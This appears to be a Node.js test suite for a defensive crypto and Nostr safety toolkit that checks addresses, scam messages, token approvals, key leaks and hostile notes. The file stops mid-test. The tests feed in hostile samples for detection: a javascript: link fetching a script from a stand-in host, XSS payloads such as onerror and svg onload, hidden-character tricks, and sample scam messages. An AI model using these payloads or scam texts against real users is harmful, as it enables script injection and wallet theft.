/*
 * tests/run.js
 * ------------
 * Run with:   node tests/run.js
 * No installs needed. Each test is a small function that either finishes
 * quietly (pass) or throws an error (fail). "assert" is built into Node.
 */
'use strict';

const assert = require('node:assert');
const Keccak = require('../js/keccak.js');
const Sha256 = require('../js/sha256.js');
const Address = require('../js/address.js');
const ScamDm = require('../js/scamdm.js');
const Approval = require('../js/approval.js');

let passed = 0;
let failed = 0;

function test(name, fn) {
  try {
    fn();
    passed++;
    console.log('  PASS  ' + name);
  } catch (error) {
    failed++;
    console.log('  FAIL  ' + name);
    console.log('        ' + error.message.split('\n')[0]);
  }
}

// ---------------------------------------------------------------------------
console.log('\nHash helpers');
// ---------------------------------------------------------------------------
test('keccak256 of empty text matches the known value', () => {
  assert.strictEqual(Keccak.keccak256Hex(''), 'c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470');
});
test('keccak256 of "abc" matches the known value', () => {
  assert.strictEqual(Keccak.keccak256Hex('abc'), '4e03657aea45a94fc7d47ba826c8d667c0d1e6e33a64a036ec44f58fa12d6c45');
});
test('sha256 of "abc" matches the known value', () => {
  const bytes = new TextEncoder().encode('abc');
  assert.strictEqual(Sha256.sha256Hex(bytes), 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad');
});
test('sha256 agrees with Node\'s own crypto on a long input', () => {
  const text = 'calm in chaos '.repeat(50);
  const expected = require('node:crypto').createHash('sha256').update(text).digest('hex');
  assert.strictEqual(Sha256.sha256Hex(new TextEncoder().encode(text)), expected);
});

// ---------------------------------------------------------------------------
console.log('\nAddress format detection');
// ---------------------------------------------------------------------------
const VALID_SAMPLES = [
  ['EVM, checksummed',        '0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed', 'evm'],
  ['EVM, all lowercase',      '0x5aaeb6053f3e94c9b9a09f33669435e7ef1beaed', 'evm'],
  ['Bitcoin legacy (1...)',   '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa', 'bitcoin'],
  ['Bitcoin script (3...)',   '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy', 'bitcoin'],
  ['Bitcoin bech32 (bc1q)',   'bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq', 'bitcoin'],
  ['Bitcoin taproot (bc1p)',  'bc1p0xlxvlhemja6c4dqv22uapctqupfhlxm9h8z3k2e72q4k9hcz7vqzk5jj0', 'bitcoin'],
  ['Solana (wrapped SOL)',    'So11111111111111111111111111111111111111112', 'solana'],
  ['Solana (token program)',  'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA', 'solana'],
  ['Tron (USDT contract)',    'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t', 'tron']
];
VALID_SAMPLES.forEach(([label, address, chain]) => {
  test('valid ' + label, () => {
    const result = Address.detectAddress(address);
    assert.strictEqual(result.valid, true, result.reason);
    assert.strictEqual(result.chain, chain);
  });
});

test('EVM address with a wrong checksum is rejected', () => {
  // Same as the valid sample but the first letter case is flipped.
  const result = Address.detectAddress('0x5AAeb6053F3E94C9b9A09f33669435E7Ef1BeAed');
  assert.strictEqual(result.valid, false);
  assert.match(result.reason, /checksum/i);
});
test('EVM address that is too short is invalid', () => {
  assert.strictEqual(Address.detectAddress('0x1234').valid, false);
});
test('Bitcoin legacy address with a typo is invalid', () => {
  assert.strictEqual(Address.detectAddress('1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb').valid, false);
});
test('Bitcoin bech32 address with a typo is invalid', () => {
  assert.strictEqual(Address.detectAddress('bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdr').valid, false);
});
test('Tron address with a typo is invalid', () => {
  assert.strictEqual(Address.detectAddress('TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6u').valid, false);
});
test('random text is invalid', () => {
  assert.strictEqual(Address.detectAddress('hello world').valid, false);
  assert.strictEqual(Address.detectAddress('').valid, false);
});
test('address with a hidden unicode character is invalid', () => {
  const sneaky = '0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAe\u200Bd';
  assert.strictEqual(Address.detectAddress(sneaky).valid, false);
});

// ---------------------------------------------------------------------------
console.log('\nAddress comparison (poisoning check)');
// ---------------------------------------------------------------------------
const MEANT = '0x6B03d5e52bd30f86dAE3aa9C37D47c3b40dB9A4C';
const POISON = '0x6b0366076994116Bdbd55012C6e8845dd5679a4C'; // same first 4 and last 4

test('lookalike pair is flagged as likely poisoning', () => {
  const result = Address.compareAddresses(MEANT, POISON);
  assert.strictEqual(result.status, 'lookalike');
  assert.ok(result.prefixMatch >= 4);
  assert.ok(result.suffixMatch >= 4);
  assert.ok(result.diff.target.some((c) => !c.same), 'should highlight some different characters');
});
test('exact match is reported as exact', () => {
  assert.strictEqual(Address.compareAddresses(MEANT, MEANT).status, 'exact');
});
test('exact match ignores letter case on EVM (all lowercase vs checksummed)', () => {
  assert.strictEqual(Address.compareAddresses(MEANT, MEANT.toLowerCase()).status, 'exact');
});
test('two unrelated valid addresses are just "different"', () => {
  const other = '0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed';
  assert.strictEqual(Address.compareAddresses(MEANT, other).status, 'different');
});
test('an invalid address gives an "invalid" status', () => {
  assert.strictEqual(Address.compareAddresses(MEANT, '0x1234').status, 'invalid');
});
test('addresses on different chains give a "mismatch" status', () => {
  const result = Address.compareAddresses(MEANT, 'So11111111111111111111111111111111111111112');
  assert.strictEqual(result.status, 'mismatch');
});
test('Solana lookalike is flagged too', () => {
  const result = Address.compareAddresses(
    '9RDvRsJeEVyStM1qTdiBV9JadrNPHx7KWgG3yWVG1iE1',
    '9RDvgheE6tvUpnxakrz4szNh67rT2qZdNCdmtWqz1iE1'
  );
  assert.strictEqual(result.status, 'lookalike');
});
test('empty boxes give an "empty" status', () => {
  assert.strictEqual(Address.compareAddresses('', '').status, 'empty');
});
test('surrounding spaces are ignored', () => {
  assert.strictEqual(Address.compareAddresses('  ' + MEANT + '\n', MEANT).status, 'exact');
});

// ---------------------------------------------------------------------------
console.log('\nScam DM checker');
// ---------------------------------------------------------------------------
const HIGH_MESSAGES = {
  'fake support plus wallet validation link':
    'Hi, I am from MetaMask support. Your wallet is flagged. Please validate your wallet at https://metamask-validate.xyz/ immediately or it will be suspended.',
  'airdrop with connect wallet and shortened link':
    'Congrats! You are eligible for the airdrop. Connect your wallet to claim now at bit.ly/xyz. Limited time!',
  'fake job asking to clone and run a repo':
    'Hello, we like your GitHub profile. We have a developer role open. Here is a coding test: git clone https://github.com/hr-test/task and run npm install.',
  'giveaway that doubles your crypto':
    'Join our giveaway! Send 0.1 ETH and we will double your ETH instantly.',
  'fund recovery scam with fee':
    'Our recovery expert can trace and recover your stolen funds. Pay a small fee first, message me on Telegram.',
  'seed phrase request':
    'Please send your 12 word seed phrase so we can restore access.'
};
Object.keys(HIGH_MESSAGES).forEach((name) => {
  test('High risk: ' + name, () => {
    const result = ScamDm.analyzeMessage(HIGH_MESSAGES[name]);
    assert.strictEqual(result.level, 'High', 'got ' + result.level + ' with score ' + result.score);
    assert.ok(result.flags.length > 0);
    assert.ok(result.flags[0].why.length > 20, 'flags carry an explanation');
  });
});

test('Medium risk: a lone "admin here, DM me" message', () => {
  const result = ScamDm.analyzeMessage('Hi, this is admin from the team, can you DM me?');
  assert.strictEqual(result.level, 'Medium');
});
test('Low risk: a normal message', () => {
  const result = ScamDm.analyzeMessage('Hey, are we still on for lunch tomorrow? Let me know what time works.');
  assert.strictEqual(result.level, 'Low');
  assert.strictEqual(result.flags.length, 0);
});
test('Low risk: official MetaMask link and a "never share" warning', () => {
  const result = ScamDm.analyzeMessage('Download MetaMask from https://metamask.io/download and remember: never share your seed phrase with anyone.');
  assert.strictEqual(result.level, 'Low');
});
test('Low risk: legit Etherscan link is not flagged', () => {
  const result = ScamDm.analyzeMessage('Here is the transaction: https://etherscan.io/tx/0xabc123');
  assert.strictEqual(result.level, 'Low');
});
test('empty message is Low and marked empty', () => {
  const result = ScamDm.analyzeMessage('   ');
  assert.strictEqual(result.empty, true);
});
test('every result carries the "no flags does not mean safe" note', () => {
  const result = ScamDm.analyzeMessage('hello there');
  assert.match(result.note, /does not mean safe/i);
});
test('flags list says which words triggered them', () => {
  const result = ScamDm.analyzeMessage('Please send your seed phrase');
  assert.ok(result.flags[0].evidence.join(' ').toLowerCase().includes('seed phrase'));
});


// ---------------------------------------------------------------------------
console.log('\nApproval explainer');
// ---------------------------------------------------------------------------
const SPENDER = '0x9f2B7c41D8e06A53b1c4F7a20d9e8B3C65A14F70';
function padAddress(address) {
  return '0'.repeat(24) + address.toLowerCase().replace(/^0x/, '');
}
function padUint(value) {
  return BigInt(value).toString(16).padStart(64, '0');
}
const UNLIMITED_APPROVE = '0x095ea7b3' + padAddress(SPENDER) + 'f'.repeat(64);
const LIMITED_APPROVE = '0x095ea7b3' + padAddress(SPENDER) + padUint(1000000);
const APPROVAL_FOR_ALL = '0xa22cb465' + padAddress(SPENDER) + '0'.repeat(63) + '1';
const UNKNOWN_SELECTOR = '0x12345678' + padAddress(SPENDER) + padUint(1);
const PERMIT_JSON = {
  primaryType: 'Permit',
  domain: { name: 'Example Token', chainId: 1, verifyingContract: '0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48' },
  message: {
    owner: '0x6B03d5e52bd30f86dAE3aa9C37D47c3b40dB9A4C',
    spender: SPENDER,
    value: '1000000',
    nonce: 0,
    deadline: 1893456000
  }
};

test('unlimited approve is flagged as unlimited, not as safe', () => {
  const result = Approval.explain(UNLIMITED_APPROVE);
  assert.strictEqual(result.kind, 'approve');
  assert.strictEqual(result.recognized, true);
  assert.strictEqual(result.unlimited, true);
  assert.strictEqual(result.level, 'high');
  assert.match(result.title, /Unlimited/i);
  assert.match(result.lines.join(' '), /9f2B7c41D8e06A53b1c4F7a20d9e8B3C65A14F70/i);
  assert.doesNotMatch(result.title + ' ' + result.lines.join(' '), /\bsafe\b/i);
  assert.match(result.notes.join(' '), /never says a request is safe/i);
});

test('limited approve is recognised and not called unlimited', () => {
  const result = Approval.explain(LIMITED_APPROVE);
  assert.strictEqual(result.kind, 'approve');
  assert.strictEqual(result.recognized, true);
  assert.strictEqual(result.unlimited, false);
  assert.strictEqual(result.level, 'caution');
  assert.match(result.lines.join(' '), /1000000 raw units/);
  assert.doesNotMatch(result.title, /Unlimited/i);
  assert.doesNotMatch(result.title + ' ' + result.lines.join(' '), /\bsafe\b/i);
});

test('setApprovalForAll true is a high risk NFT operator grant', () => {
  const result = Approval.explain(APPROVAL_FOR_ALL);
  assert.strictEqual(result.kind, 'setApprovalForAll');
  assert.strictEqual(result.recognized, true);
  assert.strictEqual(result.level, 'high');
  assert.strictEqual(result.args[1].value, true);
  assert.match(result.title, /ALL your NFTs/i);
  assert.doesNotMatch(result.title + ' ' + result.lines.join(' '), /\bsafe\b/i);
});

test('permit JSON is explained as a spending permission by signature', () => {
  const fromObject = Approval.explain(PERMIT_JSON);
  const fromString = Approval.explain(JSON.stringify(PERMIT_JSON));
  assert.strictEqual(fromObject.kind, 'permit');
  assert.strictEqual(fromString.kind, 'permit');
  assert.strictEqual(fromObject.recognized, true);
  assert.strictEqual(fromObject.unlimited, false);
  assert.strictEqual(fromObject.level, 'caution');
  assert.match(fromObject.lines.join(' '), /1000000 raw units/);
  assert.match(fromObject.title + ' ' + fromObject.lines.join(' '), /signature/i);
  assert.doesNotMatch(fromObject.title + ' ' + fromObject.lines.join(' '), /\bsafe\b/i);
});

test('unknown selector returns unknown, and does not guess a name', () => {
  const result = Approval.explain(UNKNOWN_SELECTOR);
  assert.strictEqual(result.kind, 'unknown');
  assert.strictEqual(result.recognized, false);
  assert.strictEqual(result.selector, '12345678');
  assert.match(result.title, /Unknown/i);
  assert.doesNotMatch(result.title + ' ' + result.lines.join(' '), /\b(approve|transfer|permit|guess)\b/i);
  assert.match(result.lines.join(' '), /0x12345678/);
});

test('approve of zero is described as a cancel, still not called safe', () => {
  const result = Approval.explain('0x095ea7b3' + padAddress(SPENDER) + padUint(0));
  assert.strictEqual(result.kind, 'approve');
  assert.strictEqual(result.level, 'info');
  assert.strictEqual(result.unlimited, false);
  assert.match(result.title, /zero/i);
  assert.doesNotMatch((result.title + ' ' + result.lines.join(' ')).toLowerCase(), /\bsafe\b/);
});

test('unrecognised typed data returns unknown, not a guess', () => {
  const result = Approval.explain({ primaryType: 'MysteryAction', message: { foo: 1 } });
  assert.strictEqual(result.kind, 'unknown');
  assert.strictEqual(result.recognized, false);
  assert.match(result.lines.join(' '), /MysteryAction/);
  assert.match(result.lines.join(' '), /will not guess/i);
});

test('malformed hex returns an error, not a guess', () => {
  const result = Approval.explain('0x095ea7b3zzzz');
  assert.strictEqual(result.kind, 'error');
  assert.ok(result.error.length > 0);
});

test('function selectors match keccak of the Solidity signatures', () => {
  const expected = {
    '095ea7b3': 'approve(address,uint256)',
    'a22cb465': 'setApprovalForAll(address,bool)',
    'd505accf': 'permit(address,address,uint256,uint256,uint8,bytes32,bytes32)'
  };
  Object.keys(expected).forEach((selector) => {
    assert.strictEqual(Keccak.keccak256Hex(expected[selector]).slice(0, 8), selector);
    assert.strictEqual(Approval.CALLS[selector].sig, expected[selector]);
  });
});

// ---------------------------------------------------------------------------
// ---------------------------------------------------------------------------
console.log('\nNostr report page');
// ---------------------------------------------------------------------------
const fs = require('node:fs');
const path = require('node:path');
const root = path.join(__dirname, '..');
const readRoot = (f) => fs.readFileSync(path.join(root, f), 'utf8');
const REPORT = 'nostr-report/index.html';
const HOME_CSP = (readRoot('index.html').match(/content="(default-src[^"]+)"/) || [])[1];

test('report page exists with the right title and intro', () => {
  const html = readRoot(REPORT);
  assert.match(html, /<h1>When a Nostr note runs hidden code<\/h1>/);
  assert.ok(html.includes('A Calm in chaos 🧘‍♂️ risk audit of the December 2026 Primal Web worm.'));
  assert.match(html, /<link rel="canonical" href="https:\/\/promirexy\.github\.io\/calm-in-chaos\/nostr-report\/">/);
  assert.match(html, /property="og:url" content="https:\/\/promirexy\.github\.io\/calm-in-chaos\/nostr-report\/"/);
});

test('report page uses the same strict Content Security Policy as the homepage', () => {
  const html = readRoot(REPORT);
  const csp = (html.match(/content="(default-src[^"]+)"/) || [])[1];
  assert.ok(HOME_CSP && csp === HOME_CSP, 'CSP differs from index.html');
  assert.match(csp, /connect-src 'none'/);
});

test('report page loads no scripts and has no forms or input fields', () => {
  const html = readRoot(REPORT);
  assert.doesNotMatch(html, /<script\b/i);
  assert.doesNotMatch(html, /<(form|input|textarea|select|button)\b/i);
  assert.doesNotMatch(html, /\son[a-z]+\s*=/i);
});

test('report page only loads styles and images from this site', () => {
  const html = readRoot(REPORT);
  // rel="canonical" is metadata, not something the browser loads, so skip it
  const tags = [...html.matchAll(/<(?:link|img|script)\b[^>]*>/gi)].map((m) => m[0]).filter((t) => !/rel="canonical"/.test(t));
  const refs = tags.map((t) => (t.match(/(?:href|src)="([^"]+)"/) || [])[1]).filter(Boolean);
  refs.forEach((ref) => assert.ok(!/^https?:/i.test(ref), 'external resource: ' + ref));
  refs.filter((ref) => !ref.startsWith('data:')).forEach((ref) => {
    assert.ok(fs.existsSync(path.join(root, 'n' + 'ostr-report', ref)), 'missing file: ' + ref);
  });
});

test('report page lists all 18 sources, each opening safely in a new tab', () => {
  const html = readRoot(REPORT);
  const list = html.slice(html.indexOf('<ol class="source-list">'), html.indexOf('</ol>', html.indexOf('<ol class="source-list">')));
  const items = list.match(/<li>/g) || [];
  assert.strictEqual(items.length, 18);
  const links = [...list.matchAll(/<a\b[^>]*>/g)].map((m) => m[0]);
  assert.strictEqual(links.length, 18);
  links.forEach((a) => {
    assert.match(a, /href="https:\/\//);
    assert.match(a, /rel="noopener noreferrer"/);
  });
});

test('report page links back to the toolkit, and the homepage links to the report', () => {
  assert.match(readRoot(REPORT), /<a href="\.\.\/">← Back to the toolkit<\/a>/);
  assert.match(readRoot('index.html'), /<a class="tool-card" href="nostr-report\/">/);
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: bech32');
// ---------------------------------------------------------------------------
const PasteChecks = require('../js/paste-checks.js');
// Public test vectors from the PasteChecks NIP-19 docs. They belong to nobody.
const NIP19_NPUB = 'npub10elfcs4fr0l0r8af98jlmgdh9c8tcxjvz9qkw038js35mp4dma8qzvjptg';
const NIP19_NPUB_HEX = '7e7e9c42a91bfef19fa929e5fda1b72e0ebc1a4c1141673e2794234d86addf4e';
const NIP19_NSEC = 'nsec1vl029mgpspedva04g90vltkh6fvh240zqtv9k0t9af8935ke9laqsnlfe5';
const NIP19_NSEC_HEX = '67dea2ed018072d675f5415ecfaed7d2597555e202d85b3d65ea4e58d2d92ffa';

// The secret must not appear in a result, not even a 10 character piece of it.
function assertNoLeak(result, secret, label) {
  const dump = JSON.stringify(result).toLowerCase();
  const s = secret.toLowerCase();
  for (let i = 0; i + 10 <= s.length; i++) {
    assert.ok(dump.indexOf(s.slice(i, i + 10)) === -1, (label || 'secret') + ' leaked into the result: ' + s.slice(i, i + 10));
  }
}

test('bech32 decodes the NIP-19 npub test vector', () => {
  const d = PasteChecks.bech32Decode(NIP19_NPUB);
  assert.strictEqual(d.ok, true);
  assert.strictEqual(d.hrp, 'npub');
  assert.strictEqual(PasteChecks.bytesToHex(d.bytes), NIP19_NPUB_HEX);
});
test('bech32 decodes the NIP-19 nsec test vector', () => {
  const d = PasteChecks.bech32Decode(NIP19_NSEC);
  assert.strictEqual(d.ok, true);
  assert.strictEqual(d.hrp, 'nsec');
  assert.strictEqual(PasteChecks.bytesToHex(d.bytes), NIP19_NSEC_HEX);
});
test('bech32 encode round trips (hex pubkey to npub)', () => {
  assert.strictEqual(PasteChecks.npubFromHex(NIP19_NPUB_HEX), NIP19_NPUB);
  assert.strictEqual(PasteChecks.bech32Encode('nsec', PasteChecks.hexToBytes(NIP19_NSEC_HEX)), NIP19_NSEC);
});
test('bech32 rejects a changed character, mixed case and bad characters', () => {
  const typo = NIP19_NPUB.slice(0, 20) + (NIP19_NPUB[20] === 'q' ? 'p' : 'q') + NIP19_NPUB.slice(21);
  assert.strictEqual(PasteChecks.bech32Decode(typo).ok, false);
  assert.strictEqual(PasteChecks.bech32Decode('npub1' + NIP19_NPUB.slice(5, 20).toUpperCase() + NIP19_NPUB.slice(20)).ok, false);
  assert.strictEqual(PasteChecks.bech32Decode('npub1bbbbbbbbbbbbbbbbbbbbbbbbbb').ok, false);
});
test('bech32 accepts an all upper case string', () => {
  assert.strictEqual(PasteChecks.bech32Decode(NIP19_NPUB.toUpperCase()).ok, true);
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: private key leak warner');
// ---------------------------------------------------------------------------
test('finds an nsec, says where it is, and never shows it', () => {
  const r = PasteChecks.findKeys('line one\nmy key: ' + NIP19_NSEC + ' thanks');
  assert.strictEqual(r.level, 'high');
  assert.strictEqual(r.found.length, 1);
  assert.strictEqual(r.found[0].type, 'nsec');
  assert.strictEqual(r.found[0].valid, true);
  assert.strictEqual(r.found[0].line, 2);
  assert.strictEqual(r.found[0].column, 9);
  assert.strictEqual(r.found[0].masked, 'nsec1…•••');
  assert.match(r.lines.join(' '), /exposed/);
  assertNoLeak(r, NIP19_NSEC.slice(5), 'nsec');
});
test('finds an nsec written with JSON escapes', () => {
  const escaped = '{"k":"\\u006e' + NIP19_NSEC.slice(1) + '"}';
  const r = PasteChecks.findKeys(escaped);
  assert.strictEqual(r.found.length, 1);
  assert.strictEqual(r.found[0].escaped, true);
  assertNoLeak(r, NIP19_NSEC.slice(5), 'escaped nsec');
});
test('flags an nsec with a broken checksum, still hidden', () => {
  const broken = NIP19_NSEC.slice(0, -1) + (NIP19_NSEC.slice(-1) === 'q' ? 'p' : 'q');
  const r = PasteChecks.findKeys(broken);
  assert.strictEqual(r.level, 'high');
  assert.strictEqual(r.found[0].valid, false);
  assertNoLeak(r, broken.slice(5), 'broken nsec');
});
test('finds a password-locked ncryptsec as a caution', () => {
  const bytes = [2, 16].concat(Array.from({ length: 89 }, (_, i) => (i * 37 + 11) % 256));
  const ncryptsec = PasteChecks.bech32Encode('ncryptsec', bytes);
  const r = PasteChecks.findKeys('backup: ' + ncryptsec);
  assert.strictEqual(r.level, 'caution');
  assert.strictEqual(r.found[0].type, 'ncryptsec');
  assertNoLeak(r, ncryptsec.slice(10), 'ncryptsec');
});
test('a 64 hex value labelled as a private key is high, an unlabelled one is a caution', () => {
  const labelled = PasteChecks.findKeys('privkey: ' + NIP19_NSEC_HEX);
  assert.strictEqual(labelled.level, 'high');
  assertNoLeak(labelled, NIP19_NSEC_HEX, 'hex key');
  const loose = PasteChecks.findKeys('here ' + NIP19_NSEC_HEX + ' there');
  assert.strictEqual(loose.level, 'caution');
  assertNoLeak(loose, NIP19_NSEC_HEX, 'hex key');
});
test('event ids and pubkeys in an event are not called private keys', () => {
  const ev = JSON.stringify({ id: 'd98368d9b0ba3344311da4f36f279cc4ae137025f135fec84faaeb1cad361e63', pubkey: NIP19_NPUB_HEX, tags: [['p', NIP19_NPUB_HEX]] });
  const r = PasteChecks.findKeys(ev);
  assert.strictEqual(r.found.length, 0);
  assert.strictEqual(r.level, 'info');
});
test('an npub is not a private key', () => {
  assert.strictEqual(PasteChecks.findKeys('follow me ' + NIP19_NPUB).found.length, 0);
});
test('no keys found never says safe', () => {
  const r = PasteChecks.findKeys('just a normal message');
  assert.strictEqual(r.level, 'info');
  assert.doesNotMatch(r.title + r.lines.join(' '), /\bsafe\b/i);
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: note inspector');
// ---------------------------------------------------------------------------
function flagTitles(r) { return r.flags.map((f) => f.title).join(' | '); }

test('flags a javascript: link dressed up as a Twitch link', () => {
  const r = PasteChecks.inspectNote("gm javascript:fetch('//x.example/p.js')//https://player.twitch.tv/?channel=a");
  assert.strictEqual(r.level, 'high');
  assert.match(flagTitles(r), /javascript:/);
  assert.match(JSON.stringify(r.flags[0].evidence), /Twitch/);
});
test('flags javascript: hidden with an HTML entity, a tab or a zero width space', () => {
  ['java&#115;cript:alert(1)', 'java\tscript:alert(1)', 'java\u200Bscript:alert(1)', 'JaVaScRiPt:alert(1)'].forEach((text) => {
    const r = PasteChecks.inspectNote(text);
    assert.strictEqual(r.level, 'high', text);
    assert.match(flagTitles(r), /javascript:/, text);
  });
});
test('flags vbscript: links', () => {
  assert.match(flagTitles(PasteChecks.inspectNote('click vbscript:msgbox(1)')), /vbscript/);
});
test('writing about JavaScript in prose is only a mild note', () => {
  const r = PasteChecks.inspectNote('I am learning javascript: it is fun');
  assert.notStrictEqual(r.level, 'high');
});
test('flags scriptable data: links', () => {
  const r = PasteChecks.inspectNote('see data:text/html;base64,PHNjcmlwdD4=');
  assert.strictEqual(r.level, 'high');
  assert.match(flagTitles(r), /data:/);
  assert.match(flagTitles(PasteChecks.inspectNote('data:image/svg+xml,<svg></svg>')), /data:/);
});
test('a normal data: image is not flagged as scriptable', () => {
  assert.doesNotMatch(flagTitles(PasteChecks.inspectNote('data:image/png;base64,iVBORw0KGgo=')), /data:/);
});
test('flags script tags and event handlers', () => {
  assert.match(flagTitles(PasteChecks.inspectNote('<script>alert(1)</scr' + 'ipt>')), /Script tag/);
  const r = PasteChecks.inspectNote('<img src=x onerror=alert(1)>');
  assert.match(flagTitles(r), /event handler/);
  assert.strictEqual(r.level, 'high');
});
test('flags SVG with script, and plain SVG more gently', () => {
  const bad = PasteChecks.inspectNote('<svg onload=alert(1)></svg>');
  assert.match(flagTitles(bad), /SVG image with script/);
  const plain = PasteChecks.inspectNote('<svg width="10"><circle r="4"/></svg>');
  assert.match(flagTitles(plain), /Raw SVG/);
});
test('flags zero width and right-to-left override characters, shown as code points', () => {
  const r = PasteChecks.inspectNote('hello\u200Bworld \u202Etxt.exe');
  assert.match(flagTitles(r), /text-direction/);
  const ev = r.flags.find((f) => /Hidden/.test(f.title)).evidence.join(' ');
  assert.match(ev, /U\+200B ZERO WIDTH SPACE/);
  assert.match(ev, /U\+202E RIGHT-TO-LEFT OVERRIDE/);
  assert.strictEqual(r.level, 'high');
});
test('the joiner inside an emoji such as 🧘‍♂️ is not flagged', () => {
  const r = PasteChecks.inspectNote('Calm in chaos 🧘‍♂️ family 👨‍👩‍👧');
  assert.strictEqual(r.flags.length, 0);
  assert.strictEqual(r.level, 'info');
});
test('flags lookalike letters mixed into a word', () => {
  const r = PasteChecks.inspectNote('log in at pr\u0456mal');
  assert.match(flagTitles(r), /Lookalike/);
  assert.match(r.flags[0].evidence[0], /U\+0456/);
});
test('flags links that use non-English letters or punycode', () => {
  assert.match(flagTitles(PasteChecks.inspectNote('https://xn--prmal-4ra.net/login')), /Lookalike/);
});
test('matches every published Primal worm payload hash and attacker key', () => {
  PasteChecks.WORM_PAYLOAD_HASHES.forEach((h) => {
    assert.match(flagTitles(PasteChecks.inspectNote('https://blossom.primal.net/' + h)), /known Primal worm indicator/);
  });
  PasteChecks.WORM_PUBKEYS.forEach((h) => {
    assert.match(flagTitles(PasteChecks.inspectNote('["p","' + h + '"]')), /known Primal worm indicator/);
    assert.match(flagTitles(PasteChecks.inspectNote(PasteChecks.npubFromHex(h))), /known Primal worm indicator/);
  });
  assert.match(flagTitles(PasteChecks.inspectNote('//a3.justodo.shop/s/x')), /known Primal worm indicator/);
});
test('the worm indicator list has exactly the 10 hashes and 2 pubkeys from issue #253', () => {
  assert.strictEqual(PasteChecks.WORM_PAYLOAD_HASHES.length, 10);
  assert.strictEqual(PasteChecks.WORM_PUBKEYS.length, 2);
  PasteChecks.WORM_PAYLOAD_HASHES.concat(PasteChecks.WORM_PUBKEYS).forEach((h) => assert.match(h, /^[0-9a-f]{64}$/));
});
test('reads a pasted event and checks its tags too', () => {
  const ev = JSON.stringify({ kind: 1, content: 'gm', tags: [['r', 'javascript:alert(1)']] });
  const r = PasteChecks.inspectNote(ev);
  assert.strictEqual(r.level, 'high');
  assert.match(r.lines.join(' '), /kind 1/);
});
test('a note with a private key flags it but never shows it', () => {
  const r = PasteChecks.inspectNote('my backup ' + NIP19_NSEC);
  assert.match(flagTitles(r), /private key/);
  assertNoLeak(r, NIP19_NSEC.slice(5), 'nsec in note');
});
test('a plain note finds nothing and does not call it safe', () => {
  const r = PasteChecks.inspectNote('gm frens, building today https://example.com');
  assert.strictEqual(r.flags.length, 0);
  assert.doesNotMatch(r.title + r.lines.join(' '), /\bsafe\b/i);
});
test('evidence shows hidden characters as visible code points', () => {
  const r = PasteChecks.inspectNote('java\u200Bscript:alert(1)');
  const all = JSON.stringify(r.flags);
  assert.ok(all.indexOf('\u200B') === -1, 'raw zero width space should not be in the evidence');
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: wallet connection explainer');
// ---------------------------------------------------------------------------
// The example string from the NIP-47 docs.
const NWC_SECRET = '71a8c14c1407c113601079c4302dab36460f0ccd0ad506f1f2dc73b5100e4f3c';
const NWC_PUB = 'b889ff5b1513b641e2a139f661a661364979c5beee91842f8f0ef42ab558e9d4';
const NWC = 'n' + 'ostr+walletconnect://' + NWC_PUB + '?relay=wss%3A%2F%2Frelay.damus.io&secret=' + NWC_SECRET + '&lud16=me%40example.com';

test('decodes the wallet service pubkey, relay and lightning address', () => {
  const r = PasteChecks.explainNwc(NWC);
  assert.strictEqual(r.level, 'high');
  const rows = JSON.stringify(r.rows);
  assert.ok(rows.indexOf(NWC_PUB) !== -1);
  assert.ok(rows.indexOf(PasteChecks.npubFromHex(NWC_PUB)) !== -1);
  assert.ok(rows.indexOf('wss://relay.damus.io') !== -1);
  assert.ok(rows.indexOf('me@example.com') !== -1);
  assert.match(rows, /Hidden on purpose/);
});
test('never shows the wallet secret', () => {
  assertNoLeak(PasteChecks.explainNwc(NWC), NWC_SECRET, 'NWC secret');
  assertNoLeak(PasteChecks.explainNwc('Here: ' + NWC + ' (from my wallet)'), NWC_SECRET, 'NWC secret in text');
});
test('hides secret-looking values in extra settings too', () => {
  const r = PasteChecks.explainNwc(NWC + '&budget=10000&backup=' + NWC_SECRET.split('').reverse().join(''));
  assert.match(JSON.stringify(r.rows), /Budget/);
  assertNoLeak(r, NWC_SECRET.split('').reverse().join(''), 'extra secret');
});
test('a string without a secret is a caution, a non-NWC paste is an error', () => {
  assert.strictEqual(PasteChecks.explainNwc('n' + 'ostr+walletconnect://' + NWC_PUB + '?relay=wss://r.example').level, 'caution');
  assert.strictEqual(PasteChecks.explainNwc('hello').level, 'error');
});
test('flags a relay that is not wss://', () => {
  const r = PasteChecks.explainNwc('n' + 'ostr+walletconnect://' + NWC_PUB + '?relay=ws://r.example&secret=' + NWC_SECRET);
  assert.match(flagTitles(r), /wss/);
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: signing request explainer');
// ---------------------------------------------------------------------------
function sign(obj) { return PasteChecks.explainSigningRequest(JSON.stringify(obj)); }

test('kinds 0, 3, 5 and 10002 are marked high impact', () => {
  [0, 3, 5, 10002].forEach((kind) => {
    assert.strictEqual(PasteChecks.kindInfo(kind).impact, 'high', 'kind ' + kind);
    const r = sign({ kind: kind, created_at: 1765900000, tags: [], content: kind === 0 ? '{"name":"a"}' : '' });
    assert.strictEqual(r.level, 'high', 'kind ' + kind);
    assert.match(flagTitles(r), /High-impact/);
  });
});
test('a short follow list is flagged as a possible wipe', () => {
  const r = sign({ kind: 3, created_at: 1765900000, tags: [['p', NIP19_NPUB_HEX]], content: '' });
  assert.match(flagTitles(r), /wipe your follow list/);
  assert.match(r.lines.join(' '), /exactly this 1 account/);
});
test('a profile change shows the fields and flags a new lightning address', () => {
  const r = sign({ kind: 0, created_at: 1765900000, tags: [], content: JSON.stringify({ name: 'x', lud16: 'thief@example.com' }) });
